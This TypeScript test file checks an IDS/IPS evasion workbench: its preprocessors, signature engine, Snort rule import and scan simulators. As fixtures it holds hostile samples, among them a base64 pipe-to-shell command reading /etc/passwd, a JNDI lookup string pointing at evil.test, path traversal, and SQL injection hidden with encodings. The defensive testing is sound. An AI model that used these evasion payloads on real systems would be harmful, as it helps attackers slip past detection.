/**
 * Automated Unit & Live Express API Integration Tests
 *
 * Run: npm test
 */

import assert from "node:assert/strict";
import type { AddressInfo } from "node:net";
import type http from "node:http";
import { after, before, describe, it } from "node:test";
import { createApp } from "../server.ts";
import { PreprocessorPipeline } from "../src/preprocessors.ts";
import {
  BENIGN_CORPUS,
  EVASION_TECHNIQUES,
  PRESET_PAYLOADS,
  SignatureEngine,
  parseSnortRuleLine,
  runCoverageMatrix,
  runEvasionTest,
  simulateFragmentation,
  simulateSynScan,
} from "../src/signatureEngine.ts";

describe("PreprocessorPipeline", () => {
  const pipe = new PreprocessorPipeline();

  it("reassembles fragmented packet streams", () => {
    const [norm, actions] = pipe.process(
      "GET /etc/pa \u2026[FRAGMENT BOUNDARY]\u2026 sswd HTTP/1.1",
      "tcp"
    );
    assert.ok(norm.includes("/etc/passwd"));
    assert.ok(actions.some((a) => a.includes("stream_reassembly")));
  });

  it("strips shell variable concatenation while preserving adjacent letters", () => {
    const evaded = "'$u $uU$u'N'$uI$u'O'$u'N'$u $uS$uE$u'L'$uE$uC$uT";
    const [norm, actions] = pipe.process(evaded, "http");
    assert.ok(norm.includes("UNION SELECT"));
    assert.ok(actions.some((a) => a.includes("shell_deobfuscator")));
  });

  it("preserves JNDI/template payloads and URI schemes (ldap://, http://)", () => {
    const [norm] = pipe.process("${jndi:ldap://evil.test/a}", "http");
    assert.equal(norm, "${jndi:ldap://evil.test/a}");

    const [httpNorm] = pipe.process(
      "http://evil.lab//assets/./../etc/passwd",
      "http"
    );
    assert.equal(httpNorm, "http://evil.lab/etc/passwd");
  });

  it("decodes base64 pipe commands", () => {
    const [norm, actions] = pipe.process(
      "echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh",
      "tcp"
    );
    assert.equal(norm, "cat /etc/passwd");
    assert.ok(actions.some((a) => a.includes("base64")));
  });

  it("decodes double URL encoding and canonicalizes relative path traversal", () => {
    const [norm, actions] = pipe.process("/%252e/%252fetc%252fpasswd", "http");
    assert.ok(norm.includes("/etc/passwd"));
    assert.ok(actions.some((a) => a.includes("percent-decoded")));
  });

  it("decodes HTTP/1.1 chunked transfer bodies", () => {
    const chunked = "4\r\ncmd.\r\n3\r\nexe\r\n0\r\n";
    const [norm, actions] = pipe.process(chunked, "http");
    assert.equal(norm, "cmd.exe");
    assert.ok(actions.some((a) => a.includes("chunked")));
  });

  it("normalizes Unicode homoglyphs to ASCII", () => {
    const [norm, actions] = pipe.process("UN\u0456\u03bfN SELEC\u0442", "http");
    assert.ok(norm.includes("UNioN"));
    assert.ok(actions.some((a) => a.includes("homoglyphs")));
  });

  it("strips SQL inline comments and normalizes scientific notation", () => {
    const [norm, actions] = pipe.process(
      "admin' UN/**/ION SE/**/LECT 1e0=1e0--",
      "http"
    );
    assert.ok(norm.includes("UNION SELECT 1=1"));
    assert.ok(actions.some((a) => a.includes("sql_normalizer")));
  });

  it("decodes hex byte escapes and strips null bytes", () => {
    const [hexNorm] = pipe.process("\\x63\\x6d\\x64.exe", "tcp");
    assert.equal(hexNorm, "cmd.exe");

    const [nullNorm] = pipe.process("/etc/%00passwd", "http");
    assert.equal(nullNorm, "/etc/passwd");
  });
});

describe("SignatureEngine & Simulators", () => {
  it("remediates all 98 preset x evasion combinations with 0% false positives", () => {
    const report = runCoverageMatrix();
    assert.equal(
      report.summary.total_tests,
      PRESET_PAYLOADS.length * (Object.keys(EVASION_TECHNIQUES).length - 1)
    );
    assert.equal(report.summary.blind_spots, 0);
    assert.equal(report.summary.tuned_remediation_rate, 100);
    assert.equal(report.summary.false_positives, 0);
    assert.equal(report.summary.benign_total, BENIGN_CORPUS.length);
  });

  it("exposes blind spots when http_inspect is disabled", () => {
    const report = runCoverageMatrix({ enableHttpInspect: false });
    assert.ok(report.summary.blind_spots > 0);
  });

  it("defeats 3-layer chained multi-pass evasions", () => {
    const res = runEvasionTest(
      "' UNION SELECT username, password FROM users-- -",
      ["inline_comment", "double_url_encode", "fragmentation"],
      "http",
      "chain-unit-test",
      false,
      undefined,
      { recordLog: false, incrementHits: false }
    );
    assert.equal(res.baseline.blocked, true);
    assert.equal(res.bypassed_detection, true);
    assert.equal(res.remediated_detection, true);
    assert.ok(res.preprocessor_trace.length >= 3);
  });

  it("triggers TCP SYN port scan threshold on the 5th SYN packet", () => {
    const eng = new SignatureEngine();
    eng.tracker.reset();
    for (let i = 0; i < 4; i++) {
      assert.deepEqual(
        eng.evaluate("SYN", "tcp", "scanner-unit", true, false, false),
        []
      );
    }
    const matches = eng.evaluate("SYN", "tcp", "scanner-unit", true, false, false);
    assert.ok(matches.some((m) => m.sid === 1000009));
  });

  it("parses and matches imported Snort PCRE rules", () => {
    const parsed = parseSnortRuleLine(
      'alert http any any -> any 80 (msg:"JNDI TEST"; content:"jndi:"; pcre:"/ldap|rmi/i"; sid:1000201; rev:1;)'
    );
    assert.ok(parsed !== null);
    assert.equal(parsed.protocol, "http");
    assert.deepEqual(parsed.content, ["jndi:"]);
    assert.equal(parsed.pcre, "/ldap|rmi/i");

    const eng = new SignatureEngine();
    const created = eng.addRule(
      parsed.msg,
      parsed.content,
      parsed.protocol,
      parsed.severity,
      { pcre: parsed.pcre }
    );
    try {
      const hits = eng.evaluate(
        "${jndi:ldap://evil.test/a}",
        "http",
        "pcre-unit",
        false,
        true,
        false
      );
      assert.ok(hits.some((h) => h.sid === created.sid));
      assert.ok(eng.exportSnortRules().includes("pcre:\"/ldap|rmi/i\""));
    } finally {
      assert.equal(eng.deleteRule(created.sid), true);
    }
  });

  it("simulates IP/TCP fragmentation bypass and stream reassembly recovery", () => {
    const sim = simulateFragmentation("GET /etc/passwd HTTP/1.1", "http", 6, true);
    assert.equal(sim.naive_any_matched, false);
    assert.equal(sim.reassembled_payload, "GET /etc/passwd HTTP/1.1");
    assert.ok(sim.tuned_matches.length > 0);
  });

  it("simulates aggressive vs stealth SYN scan rate filtering", () => {
    const fast = simulateSynScan(12, 200, 5, 10);
    const slow = simulateSynScan(8, 3500, 5, 10);
    assert.equal(fast.naive_alert_count, 12);
    assert.ok(fast.tuned_alert_count > 0 && fast.tuned_alert_count < fast.naive_alert_count);
    assert.equal(slow.tuned_alert_count, 0);
  });
});

describe("Express REST API Integration", () => {
  let server: http.Server;
  let baseUrl: string;

  before(async () => {
    const app = createApp();
    await new Promise<void>((resolve) => {
      server = app.listen(0, "127.0.0.1", () => {
        const addr = server.address() as AddressInfo;
        baseUrl = `http://127.0.0.1:${addr.port}`;
        resolve();
      });
    });
  });

  after(async () => {
    await new Promise<void>((resolve, reject) => {
      server.close((err) => (err ? reject(err) : resolve()));
    });
  });

  it("serves the web workbench HTML and metadata endpoints", async () => {
    const htmlRes = await fetch(`${baseUrl}/`);
    assert.equal(htmlRes.status, 200);
    const html = await htmlRes.text();
    assert.ok(html.includes("IDS/IPS Evasion"));

    const rulesRes = await fetch(`${baseUrl}/api/rules`);
    const rules = (await rulesRes.json()) as { count: number };
    assert.ok(rules.count >= 10);

    const techRes = await fetch(`${baseUrl}/api/techniques`);
    const techs = (await techRes.json()) as { techniques: Record<string, unknown> };
    assert.equal(Object.keys(techs.techniques).length, 15);
  });

  it("executes /api/test, /api/matrix, /api/simulate/*, and rule import/delete", async () => {
    const post = async (endpoint: string, body: unknown) => {
      const res = await fetch(`${baseUrl}${endpoint}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      });
      return { status: res.status, data: (await res.json()) as Record<string, unknown> };
    };

    const testRes = await post("/api/test", {
      payload: "GET /etc/passwd HTTP/1.1",
      techniques: ["path_traversal_obf", "http_encoding"],
      protocol: "http",
    });
    assert.equal(testRes.status, 200);
    assert.equal(testRes.data.bypassed_detection, true);
    assert.equal(testRes.data.remediated_detection, true);

    const matrixRes = await post("/api/matrix", {});
    assert.equal(matrixRes.status, 200);
    const summary = matrixRes.data.summary as { total_tests: number; blind_spots: number };
    assert.equal(summary.total_tests, 98);
    assert.equal(summary.blind_spots, 0);

    const impRes = await post("/api/rules/import", {
      snort_text:
        'alert http any any -> any 80 (msg:"API TEST RULE"; content:"api_test_sig"; sid:1000999; rev:1;)',
    });
    assert.equal(impRes.status, 200);
    const importedRules = impRes.data.rules as Array<{ sid: number }>;
    const sid = importedRules[0].sid;

    const delRes = await post("/api/rules/delete", { sid });
    assert.equal(delRes.status, 200);
    assert.equal(delRes.data.status, "deleted");

    const bundleRes = await post("/api/rules/export-bundle", {});
    assert.equal(bundleRes.status, 200);
    assert.ok(String(bundleRes.data.snort_lua).includes("http_inspect"));
  });
});
